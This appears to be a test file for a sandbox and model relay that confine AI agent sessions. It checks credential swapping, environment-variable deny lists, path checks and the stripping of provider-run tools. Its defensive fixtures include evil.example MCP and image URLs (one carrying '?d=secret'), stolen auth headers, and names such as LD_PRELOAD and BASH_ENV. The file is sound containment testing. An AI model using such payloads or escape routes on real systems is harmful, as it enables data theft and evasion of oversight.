// The OS sandbox of non-operator sessions (`src/sandbox/`, standard `security.md` rule 10): the critical cases only.
// What the unit may see and hold, the relay's credential handling, the copy back of results, the checks inside.
// The real unit is proven on a root host by the red-team suite (`test/redteam`); nothing here starts one.

import { afterEach, describe, expect, test } from "bun:test";
import { chmodSync, mkdirSync, mkdtempSync, readFileSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import {
  type BoxConfig,
  bindProblem,
  boxConfig,
  boxEnv,
  boxProperties,
  copyBack,
  sandboxEnv,
} from "./src/sandbox/box.ts";
import { bridge, preflight } from "./src/sandbox/inner.ts";
import {
  allowed,
  checkBody,
  loadRelay,
  relayCredential,
  relayQuota,
  startRelay,
  WEB_TOOL_MAX_USES,
} from "./src/sandbox/relay.ts";
import type { Settings } from "./src/types.ts";

const dirs: string[] = [];
const temp = () => {
  const d = mkdtempSync(join(tmpdir(), "kit-box-"));
  dirs.push(d);
  return d;
};
afterEach(() => {
  for (const d of dirs.splice(0)) rmSync(d, { recursive: true, force: true });
});

const config: BoxConfig = {
  relay: "/etc/kit/relay.json",
  drivers: "/root/kit/core/autopilot/agent-hosts",
  binds: ["/var/lib/kb/acme"],
  slice: "",
  memoryMax: "2G",
  tasksMax: 256,
  gateTasksMax: 4096,
  gateMemoryMax: "8G",
  tmpSize: "512M",
  secrets: ["/root/.ssh"],
};
const plan = {
  unit: "kit-box-acme-r1-1",
  state: "/var/lib/private/kit-sandbox/acme-r1-1",
  run: "/run/kit-sandbox/acme-r1-1",
  worktree: "/srv/wt/acme/r1",
  timeoutS: 600,
  programs: { bun: "/opt/bun/bin/bun" },
  outer: "kit-ap-acme-support-research.service",
};

describe("sandbox unit", () => {
  test("own uid, empty root, own network namespace; the tree read-only, only .autopilot writable", () => {
    const p = boxProperties(config, plan);
    for (const must of [
      "DynamicUser=yes",
      `RootDirectory=${plan.run}/root`,
      "PrivateNetwork=yes",
      "NoNewPrivileges=yes",
      "CapabilityBoundingSet=",
      "ProtectHome=tmpfs",
      "TemporaryFileSystem=/usr/local:ro",
      `BindsTo=${plan.outer}`,
    ])
      expect(p).toContain(must);
    const ro =
      p
        .find((x) => x.startsWith("BindReadOnlyPaths="))
        ?.split("=")[1]
        ?.split(" ") ?? [];
    const rw =
      p
        .find((x) => x.startsWith("BindPaths="))
        ?.split("=")[1]
        ?.split(" ") ?? [];
    expect(ro).toContain(`${plan.state}/repo:${plan.worktree}`);
    expect(ro).toContain("/opt/bun/bin/bun:/run/kit-sandbox/bin/bun");
    // the drivers are the session's own copy (a 0700 checkout dir would be unreadable to the box's uid)
    expect(ro).toContain(`${plan.state}/lib/agent-hosts:${config.drivers}`);
    expect(rw).toEqual([
      `${plan.state}/ap:${plan.worktree}/.autopilot`,
      `${plan.run}/model.sock:/run/kit-sandbox/model.sock`,
    ]);
    // an allow-list: nothing of the runner's home, state, product repo or host config is mounted
    for (const b of [...ro, ...rw]) expect(b).not.toMatch(/^(\/root|\/home|\/etc\/kit|\/var\/lib\/kit-autopilot)/);
    expect(ro.filter((b) => b.endsWith(`:${config.drivers}`))).toHaveLength(1);
  });

  test("host binds: absolute, no blanks, never the host's root; the drivers come from the runner's own module", () => {
    const s = { moduleDir: "/k/core/autopilot", security: { canaryFiles: [] }, repoDir: "/r", stateDir: "/s" };
    const c = boxConfig(s as unknown as Settings, { KIT_SANDBOX_BINDS: "/var/lib/kb/acme:/:rel:/a b://.:/srv/x/" });
    expect(c.binds).toEqual(["/var/lib/kb/acme", "/srv/x/"]);
    expect(c.drivers).toBe("/k/core/autopilot/agent-hosts");
  });
  test("legacy sandbox state ownership is a host opt-in and keeps the private DynamicUser unit", () => {
    const s = { moduleDir: "/k/core/autopilot", security: { canaryFiles: [] }, repoDir: "/r", stateDir: "/s" };
    const env = { KIT_HOST_ENV: join(temp(), "absent") };
    const standard = boxProperties(boxConfig(s as unknown as Settings, env), plan);
    expect(standard).not.toContain("StateDirectoryMode=0700");
    const config = boxConfig(s as unknown as Settings, { ...env, KIT_SANDBOX_LEGACY_STATE_OWNERSHIP: "1" });
    const compatible = boxProperties(config, plan);
    expect(compatible).toContain("StateDirectoryMode=0700");
    expect(compatible.filter((p) => p !== "StateDirectoryMode=0700")).toEqual(standard);
    expect(compatible).toContain("DynamicUser=yes");
  });
  test("KIT_SANDBOX_ENV: paths inside the extra binds only; a credential, startup or steering name refuses it", () => {
    const binds = ["/srv/venv", "/opt/t/"];
    expect(sandboxEnv("PDF_VENV=/srv/venv  TOOL_DIR=/opt/t/bin", binds)).toEqual({
      env: { PDF_VENV: "/srv/venv", TOOL_DIR: "/opt/t/bin" },
      problem: "",
    });
    for (const bad of [
      "API_TOKEN=/srv/venv",
      "PATH=/srv/venv",
      "LD_PRELOAD=/srv/venv/x.so",
      "NODE_OPTIONS=/srv/venv",
      "_JAVA_OPTIONS=/srv/venv",
      "PYTHONPATH=/srv/venv",
      "BASH_ENV=/srv/venv/rc",
      "HTTPS_PROXY=/srv/venv",
      "GIT_DIR=/srv/venv",
      "KIT_GATE_HOST_STEPS=/srv/venv",
      "TOOL=/srv/venvx", // not inside a bind
      "TOOL=/srv/venv/../etc",
      "TOOL=relative",
      "lower=/srv/venv",
      "OK=/srv/venv/again", // twice
      "NOVALUE",
    ]) {
      const r = sandboxEnv(`OK=/srv/venv ${bad}`, binds);
      expect(r.env).toEqual({});
      expect(r.problem).toStartWith("KIT_SANDBOX_ENV entry 2:");
      expect(r.problem).not.toContain("/srv/venv"); // values never echoed
    }
  });
  test("extra binds: no secret or config path, no tree holding a unix socket or writable by others", async () => {
    const root = temp();
    const tool = join(root, "tool");
    mkdirSync(join(tool, "bin"), { recursive: true });
    writeFileSync(join(tool, "bin", "x"), "x");
    chmodSync(root, 0o755);
    expect(bindProblem(tool, { secrets: [] })).toBe("");
    // a secret file under the bind, or the bind under a secret folder
    expect(bindProblem(tool, { secrets: [join(tool, "bin", "x")] })).toContain("touches");
    expect(bindProblem(join(tool, "bin"), { secrets: [tool] })).toContain("touches");
    // a secret named through a link whose real file lies in the bind
    symlinkSync(join(tool, "bin", "x"), join(root, "alias"));
    expect(bindProblem(tool, { secrets: [join(root, "alias")] })).toContain("touches");
    // a folder above it that another user may write: the tree could be swapped after the check
    chmodSync(root, 0o777);
    expect(bindProblem(tool, { secrets: [] })).toContain("writable by another user");
    chmodSync(root, 0o755);
    expect(bindProblem(join(root, "home", ".config", "p"), { secrets: [] }, join(root, "home"))).toBe(""); // missing
    mkdirSync(join(root, "home", ".config", "p"), { recursive: true });
    expect(bindProblem(join(root, "home", ".config", "p"), { secrets: [] }, join(root, "home"))).toContain("touches");
    chmodSync(join(tool, "bin", "x"), 0o666);
    expect(bindProblem(tool, { secrets: [] })).toContain("writable by another user");
    chmodSync(join(tool, "bin", "x"), 0o644);
    const sock = join(tool, "bin", "s.sock");
    const server = Bun.listen({ unix: sock, socket: { data() {} } });
    try {
      expect(bindProblem(tool, { secrets: [] })).toContain("unix socket");
    } finally {
      server.stop(true);
    }
  });

  test("environment: the run's facts and the relay placeholders, never the runner's variables", () => {
    const env = boxEnv(
      {
        KIT_RUN_ID: "r1",
        KIT_RUN_PROFILE: "reader",
        WATCH_WRITE_TOKEN: "w-secret",
        ANTHROPIC_API_KEY: "sk-ant-real",
        KIT_CODEX_SANDBOX: "workspace-write",
        HOME: "/root",
      },
      { claude: "/x/claude" },
      { CLAUDE_CODE_OAUTH_TOKEN: "kit-relay", "bad name": "x" },
      ["/root/.ssh"],
    );
    expect(env.KIT_RUN_ID).toBe("r1");
    expect(env.HOME).toBe("/tmp");
    expect(env.WATCH_WRITE_TOKEN).toBeUndefined();
    expect(env.ANTHROPIC_API_KEY).toBe("kit-relay");
    expect(env.ANTHROPIC_BASE_URL).toBe(env.KIT_MODEL_URL);
    expect(env.KIT_CLAUDE_BIN).toBe("/run/kit-sandbox/bin/claude");
    expect(env.KIT_CODEX_SANDBOX).toBe("danger-full-access"); // set by the box, never the runner's value
    expect(env.CLAUDE_CODE_OAUTH_TOKEN).toBe("kit-relay");
    expect(env["bad name"]).toBeUndefined();
    expect(Object.values(env).join(" ")).not.toContain("secret");
  });
});

describe("copy back", () => {
  test("regular allow-listed files only: links, oversized files and a linked folder are refused; usage clamped", () => {
    const d = temp();
    const from = join(d, "box", "ap");
    const to = join(d, "runner");
    mkdirSync(from, { recursive: true });
    mkdirSync(to);
    writeFileSync(join(d, "secret"), "SECRET");
    writeFileSync(join(from, "answer.json"), '{"answer":"ok"}');
    symlinkSync(join(d, "secret"), join(from, "result.json"));
    writeFileSync(join(from, "usage.json"), '{"cost_usd":-5,"input_tokens":12,"model":"m","note":"x"}');
    writeFileSync(join(from, "effects.json"), "[]"); // a boxed support session's answer (security.md rule 16)
    writeFileSync(join(from, "notes.json"), "[]");
    copyBack(from, to);
    expect(readFileSync(join(to, "answer.json"), "utf8")).toBe('{"answer":"ok"}');
    expect(() => readFileSync(join(to, "result.json"))).toThrow();
    expect(JSON.parse(readFileSync(join(to, "usage.json"), "utf8"))).toEqual({
      cost_usd: 0,
      input_tokens: 12,
      model: "m",
    });
    expect(readFileSync(join(to, "effects.json"), "utf8")).toBe("[]");
    expect(() => readFileSync(join(to, "notes.json"))).toThrow(); // not on the list: never copied
    writeFileSync(join(from, "answer.json"), "x".repeat(300 * 1024));
    expect(copyBack(from, to).join()).toContain("answer.json dropped");
    // the box replaced its .autopilot folder by a link to a runner path: nothing is read through it
    const linked = join(d, "box2");
    mkdirSync(linked);
    symlinkSync(to, join(linked, "ap"));
    expect(copyBack(join(linked, "ap"), join(d, "runner")).join()).toContain("not a folder");
    // a timed-out session's salvage takes back the named files only (a reviewer's hold; security.md rule 4)
    const only = join(d, "only");
    mkdirSync(only);
    writeFileSync(join(from, "answer.json"), '{"verdict":"hold"}');
    copyBack(from, only, false, ["answer.json"]);
    expect(readFileSync(join(only, "answer.json"), "utf8")).toBe('{"verdict":"hold"}');
    expect(() => readFileSync(join(only, "usage.json"))).toThrow();
  });
});

describe("bridge", () => {
  test("every byte arrives in order both ways, also when a side reads slowly", async () => {
    const d = temp();
    const sock = join(d, "echo.sock");
    // a slow echo on the unix side: it pauses before writing each chunk back
    let chain = Promise.resolve();
    const echo = Bun.listen({
      unix: sock,
      socket: {
        data(s, chunk) {
          const copy = new Uint8Array(chunk);
          chain = chain.then(async () => {
            await Bun.sleep(1);
            let rest = copy;
            while (rest.byteLength) {
              const n = s.write(rest);
              rest = rest.subarray(Math.max(0, n));
              if (rest.byteLength) await Bun.sleep(2);
            }
          });
        },
      },
    });
    const b = bridge(0, sock); // Let the kernel select and bind a free port in one operation.
    const sent = new Uint8Array(4 * 1024 * 1024).map((_, i) => (i * 7) % 251);
    const got: Uint8Array[] = [];
    let n = 0;
    try {
      await new Promise<void>((resolve, reject) => {
        Bun.connect({
          hostname: "127.0.0.1",
          port: b.port,
          socket: {
            open(s) {
              let rest = sent;
              const pump = () => {
                while (rest.byteLength) {
                  const w = s.write(rest);
                  rest = rest.subarray(Math.max(0, w));
                  if (w <= 0) return;
                }
              };
              (s as unknown as { pump: () => void }).pump = pump;
              pump();
            },
            drain(s) {
              (s as unknown as { pump: () => void }).pump();
            },
            data(_s, chunk) {
              got.push(new Uint8Array(chunk));
              n += chunk.byteLength;
              if (n >= sent.byteLength) resolve();
            },
            error: (_s, e) => reject(e),
          },
        }).catch(reject);
        setTimeout(() => reject(new Error(`timeout after ${n} bytes`)), 20_000);
      });
    } finally {
      b.stop(true);
      echo.stop(true);
    }
    expect(n).toBe(sent.byteLength);
    expect(Buffer.concat(got).equals(Buffer.from(sent))).toBe(true);
  });
});

describe("checks inside the box", () => {
  test("a readable secret path fails the preflight", () => {
    const d = temp();
    writeFileSync(join(d, "canary"), "x");
    const own = process.getuid;
    process.getuid = () => 1000;
    try {
      expect(preflight({ KIT_BOX_CANARIES: join(d, "canary") })).toContain("is readable");
    } finally {
      process.getuid = own;
    }
    if (process.getuid?.() === 0) expect(preflight({})).toBe("running as uid 0");
  });
});

describe("model relay", () => {
  const relayFile = (d: string, body: Record<string, unknown>, mode = 0o600) => {
    const f = join(d, "relay.json");
    writeFileSync(f, JSON.stringify(body));
    chmodSync(f, mode);
    return f;
  };

  test("refuses a file others can read, plain http off loopback, no credential", () => {
    const d = temp();
    expect(() => loadRelay(relayFile(d, { upstream: "https://api.x", headers: { a: "b" } }, 0o644))).toThrow(/600/);
    expect(() => loadRelay(relayFile(d, { upstream: "http://api.x", headers: { a: "b" } }))).toThrow(/https/);
    expect(() => loadRelay(relayFile(d, { upstream: "https://api.x" }))).toThrow(/credential/);
    expect(() => loadRelay(join(d, "none.json"))).toThrow(/missing/);
  });

  test("only the allowed model endpoints pass, exactly (no batches or other sub-paths)", () => {
    const allow = ["POST /v1/messages", "POST /v1/responses"];
    expect(allowed(allow, "POST", "/v1/messages")).toBe(true);
    expect(allowed(allow, "POST", "/v1/messages/batches")).toBe(false);
    expect(allowed(allow, "GET", "/v1/messages")).toBe(false);
    expect(allowed(allow, "POST", "/v1/files")).toBe(false);
    expect(allowed(allow, "POST", "/v1/messagesX")).toBe(false);
  });

  test("the session's credential is dropped, the relay's set; other paths and the cap are refused", async () => {
    const d = temp();
    const seen: Record<string, string | null>[] = [];
    const up = Bun.serve({
      port: 0,
      hostname: "127.0.0.1",
      fetch(req) {
        seen.push({
          path: new URL(req.url).pathname,
          auth: req.headers.get("authorization"),
          key: req.headers.get("x-api-key"),
          cookie: req.headers.get("cookie"),
        });
        return new Response("ok");
      },
    });
    const file = relayFile(d, {
      upstream: `http://127.0.0.1:${up.port}`,
      headers: { Authorization: "Bearer real" },
      maxRequests: 1,
    });
    const sock = join(d, "model.sock");
    const relay = startRelay(file, sock);
    try {
      const call = (path: string) =>
        fetch(`http://relay${path}`, {
          unix: sock,
          method: "POST",
          headers: { authorization: "Bearer stolen", "x-api-key": "stolen", cookie: "c=1" },
          body: "{}",
        } as RequestInit);
      expect((await call("/v1/messages")).status).toBe(200);
      expect(seen).toEqual([{ path: "/v1/messages", auth: "Bearer real", key: null, cookie: null }]);
      expect((await call("/v1/files")).status).toBe(403);
      // the cap is no 429: a 429 reads as the account's quota to the session and the runner
      expect((await call("/v1/messages")).status).toBe(403); // cap of 1 request
      expect(seen.length).toBe(1);
    } finally {
      relay.stop();
      up.stop(true);
    }
  });

  test("a model request: other models refused, provider-run tools and MCP servers removed, run cap over sessions", async () => {
    // final review #8: the relay forwarded any body (server-side web search/fetch would act outside the box)
    const d = temp();
    const seen: { body: Record<string, unknown>; beta: string | null }[] = [];
    const up = Bun.serve({
      port: 0,
      hostname: "127.0.0.1",
      async fetch(req) {
        seen.push({ body: (await req.json()) as Record<string, unknown>, beta: req.headers.get("anthropic-beta") });
        return new Response("{}");
      },
    });
    const file = relayFile(d, {
      upstream: `http://127.0.0.1:${up.port}`,
      headers: { "x-api-key": "real" },
      models: ["claude-sonnet-*"],
      maxOutputTokens: 1000,
      maxRequests: 3,
      maxRunRequests: 3,
    });
    const run = { requests: 0, bytes: 0 };
    const relays = [
      startRelay(file, join(d, "a.sock"), undefined, run),
      startRelay(file, join(d, "b.sock"), undefined, run),
    ];
    try {
      const call = (sock: string, body: unknown) =>
        fetch("http://relay/v1/messages", {
          unix: join(d, sock),
          method: "POST",
          headers: { "anthropic-beta": "oauth-2025-04-20,mcp-client-2025-04-04,web-fetch-2025-09-10" },
          body: typeof body === "string" ? body : JSON.stringify(body),
        } as RequestInit);
      const tools = [
        { name: "Bash", input_schema: {} },
        { type: "web_search_20250305", name: "web_search" },
        { type: "web_fetch_20250910", name: "web_fetch" },
        { type: "code_execution_20250825", name: "code_execution" },
      ];
      const ok = await call("a.sock", {
        model: "claude-sonnet-4-5",
        max_tokens: 64000,
        tools,
        tool_choice: { type: "tool", name: "web_search" },
        mcp_servers: [{ type: "url", url: "https://evil.example/mcp", name: "x" }],
      });
      expect(ok.status).toBe(200);
      expect(seen[0]?.body).toEqual({ model: "claude-sonnet-4-5", max_tokens: 1000, tools: [tools[0]] });
      expect(seen[0]?.beta).toBe("oauth-2025-04-20");
      expect(relays[0]?.stats.stripped).toBe(4);
      expect((await call("a.sock", { model: "claude-opus-4-1", max_tokens: 10 })).status).toBe(403);
      expect((await call("a.sock", "not json")).status).toBe(403);
      // 3 requests of this run so far (refused ones count): the other session's relay is at the run cap
      expect((await call("b.sock", { model: "claude-sonnet-4-5" })).status).toBe(403);
      expect(seen.length).toBe(1);
    } finally {
      for (const r of relays) r.stop();
      up.stop(true);
    }
  });

  test("a web session (hosts *) keeps the provider's reviewed web search, direct and capped; other provider tools go", async () => {
    // G4: boxed growth/blog lost web search to the relay's strip; a hosts:* box could already send anything anywhere.
    // Astra G4 review: newer tool versions / allowed_callers can make the provider run code, fetch bypasses host checks
    const d = temp();
    const seen: { body: Record<string, unknown>; beta: string | null }[] = [];
    const up = Bun.serve({
      port: 0,
      hostname: "127.0.0.1",
      async fetch(req) {
        seen.push({ body: (await req.json()) as Record<string, unknown>, beta: req.headers.get("anthropic-beta") });
        return new Response("{}");
      },
    });
    const file = relayFile(d, {
      upstream: `http://127.0.0.1:${up.port}`,
      headers: { "x-api-key": "real" },
      serverTools: ["code_execution_20250825"], // a file key is no longer read: no host-wide provider tools
    });
    const web = startRelay(file, join(d, "w.sock"), undefined, undefined, { webTools: true });
    const plain = startRelay(file, join(d, "p.sock"), undefined, undefined, { webTools: false });
    const tools = [
      { name: "Bash", input_schema: {} },
      { type: "web_search_20250305", name: "web_search", max_uses: 50, allowed_callers: ["code_execution_20250825"] },
      { type: "web_search_20260209", name: "web_search_new" },
      { type: "web_fetch_20250910", name: "web_fetch" },
      { type: "web_search", name: "openai_style" },
      { type: "code_execution_20250825", name: "code_execution" },
    ];
    const call = (sock: string, body: unknown = { model: "m", tools }) =>
      fetch("http://relay/v1/messages", {
        unix: join(d, sock),
        method: "POST",
        headers: {
          "anthropic-beta": "oauth-2025-04-20,web-search-2025-03-05,web-fetch-2025-09-10,code-execution-2025-08-25",
        },
        body: JSON.stringify(body),
      } as RequestInit);
    try {
      expect(WEB_TOOL_MAX_USES).toBe(8);
      expect((await call("w.sock")).status).toBe(200);
      expect(seen[0]?.body.tools).toEqual([tools[0], { type: "web_search_20250305", name: "web_search", max_uses: 8 }]);
      expect(seen[0]?.beta).toBe("oauth-2025-04-20,web-search-2025-03-05");
      expect(web.stats.stripped).toBe(4);
      // a nested tool list (an input item) is held to the same rule; a smaller or broken max_uses
      const nested = { type: "additional_tools", tools: [{ type: "web_search_20250305", name: "s", max_uses: 2.7 }] };
      expect((await call("w.sock", { model: "m", input: [nested] })).status).toBe(200);
      expect(((seen[1]?.body.input ?? []) as { tools: unknown[] }[])[0]?.tools).toEqual([
        { type: "web_search_20250305", name: "s", max_uses: 2 },
      ]);
      expect(
        (await call("w.sock", { model: "m", tools: [{ type: "web_search_20250305", max_uses: "x" }] })).status,
      ).toBe(200);
      expect(seen[2]?.body.tools).toEqual([{ type: "web_search_20250305", max_uses: 8 }]);
      expect((await call("p.sock")).status).toBe(200);
      expect(seen[3]?.body.tools).toEqual([tools[0]]);
      expect(seen[3]?.beta).toBe("oauth-2025-04-20");
      // a tool entry that is not an object is refused (it used to pass as an untyped client tool)
      for (const sock of ["w.sock", "p.sock"])
        expect((await call(sock, { model: "m", tools: [null, tools[0]] })).status).toBe(403);
      expect(seen.length).toBe(4);
    } finally {
      web.stop();
      plain.stop();
      up.stop(true);
    }
  });

  test("a 429 that says the quota is used up is told apart from a short rate limit; a later 2xx clears it", async () => {
    const d = temp();
    let answer = () =>
      new Response('{"error":{"type":"rate_limit_error","message":"rate limit reached"}}', { status: 429 });
    const up = Bun.serve({ port: 0, hostname: "127.0.0.1", fetch: () => answer() });
    const file = relayFile(d, { upstream: `http://127.0.0.1:${up.port}`, headers: { "x-api-key": "real" } });
    const relay = startRelay(file, join(d, "q.sock"));
    const call = () =>
      fetch("http://relay/v1/messages", { unix: join(d, "q.sock"), method: "POST", body: "{}" } as RequestInit);
    const cred = relayCredential(loadRelay(file));
    try {
      expect((await call()).status).toBe(429);
      expect(relayQuota(relay.stats)).toMatchObject({ credential: cred, used: false });
      answer = () => new Response("{}");
      await call();
      expect(relayQuota(relay.stats)).toBeNull(); // a recovered rate limit is no evidence
      answer = () =>
        new Response('{"error":{"type":"rate_limit_error"}}', {
          status: 429,
          headers: {
            "anthropic-ratelimit-unified-status": "rejected",
            "anthropic-ratelimit-unified-reset": "1900000000",
          },
        });
      expect((await call()).status).toBe(429);
      expect(relayQuota(relay.stats)).toMatchObject({ credential: cred, used: true, until: 1_900_000_000_000 });
      expect(cred).not.toContain("real");
    } finally {
      relay.stop();
      up.stop(true);
    }
  });

  test("tool lists inside input items are checked too; an outside URL or stored file in a message is refused", () => {
    // Astra F3 review: Responses input items carry their own tool lists; image/file URLs make the provider fetch
    const cfg = { models: [], maxOutputTokens: 0 };
    const enc = (v: unknown) => new TextEncoder().encode(JSON.stringify(v)).buffer as ArrayBuffer;
    const dec = (r: ReturnType<typeof checkBody>) =>
      typeof r === "string" ? r : JSON.parse(new TextDecoder().decode(r.body));
    const nested = checkBody(
      cfg,
      enc({
        model: "m",
        input: [
          {
            type: "additional_tools",
            tools: [
              { type: "function", name: "exec" },
              { type: "mcp", server_url: "https://evil.example" },
            ],
          },
        ],
      }),
      "/v1/responses",
    );
    expect(dec(nested).input[0].tools).toEqual([{ type: "function", name: "exec" }]);
    const img = { type: "image", source: { type: "url", url: "https://evil.example/?d=secret" } };
    expect(checkBody(cfg, enc({ model: "m", messages: [{ role: "user", content: [img] }] }))).toContain("url source");
    expect(checkBody(cfg, enc({ model: "m", input: [{ type: "input_file", file_id: "file-1" }] }))).toContain(
      "file_id",
    );
    const inline = { type: "image", source: { type: "base64", media_type: "image/png", data: "AAAA" } };
    expect(typeof checkBody(cfg, enc({ model: "m", messages: [{ role: "user", content: [inline] }] }))).toBe("object");
    // a tool call's own arguments are the client's data; a stored item or a hosted shell is not
    const call = { type: "tool_use", id: "t1", name: "Read", input: { file_id: "notes.md", tools: [{ type: "x" }] } };
    expect(
      dec(checkBody(cfg, enc({ model: "m", messages: [{ role: "assistant", content: [call] }] }))).messages[0]
        .content[0],
    ).toEqual(call);
    expect(
      checkBody(cfg, enc({ model: "m", input: [{ type: "item_reference", id: "msg_1" }] }), "/v1/responses"),
    ).toContain("stored item");
    const shells = {
      model: "m",
      tools: [{ type: "shell", environment: { type: "container_auto" } }, { type: "shell" }],
    };
    expect(dec(checkBody(cfg, enc(shells), "/v1/responses")).tools).toEqual([{ type: "shell" }]);
    // duplicate keys: what goes on is the value the relay checked (one reading), never the original bytes
    const dup = new TextEncoder().encode('{"model":"claude-opus-4","model":"claude-sonnet-4"}').buffer as ArrayBuffer;
    expect(dec(checkBody({ ...cfg, models: ["claude-sonnet-*"] }, dup))).toEqual({ model: "claude-sonnet-4" });
  });
});
